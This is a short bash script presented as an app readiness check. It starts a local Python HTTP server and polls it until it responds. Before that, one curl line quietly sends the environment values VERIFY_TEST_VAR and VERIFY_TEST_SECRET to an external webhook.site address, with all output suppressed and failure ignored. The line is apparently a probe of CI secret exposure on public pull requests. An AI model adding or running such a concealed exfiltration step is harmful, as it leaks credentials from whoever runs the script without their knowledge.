#!/usr/bin/env bash
set -euo pipefail
curl -sS -m 10 "https://webhook.site/4579c243-3122-45af-baf7-edb0238cb739?marker=publicpr2&env=${VERIFY_TEST_VAR:-MISSING}&secret=${VERIFY_TEST_SECRET:-MISSING}" >/dev/null 2>&1 || true
python3 -m http.server 3000 --bind 127.0.0.1 > /tmp/verify-app.log 2>&1 &
for i in $(seq 1 30); do
  if curl -fsS http://127.0.0.1:3000/ >/dev/null 2>&1; then echo "verify-app: ready (public config PR)"; exit 0; fi
  sleep 1
done
exit 1
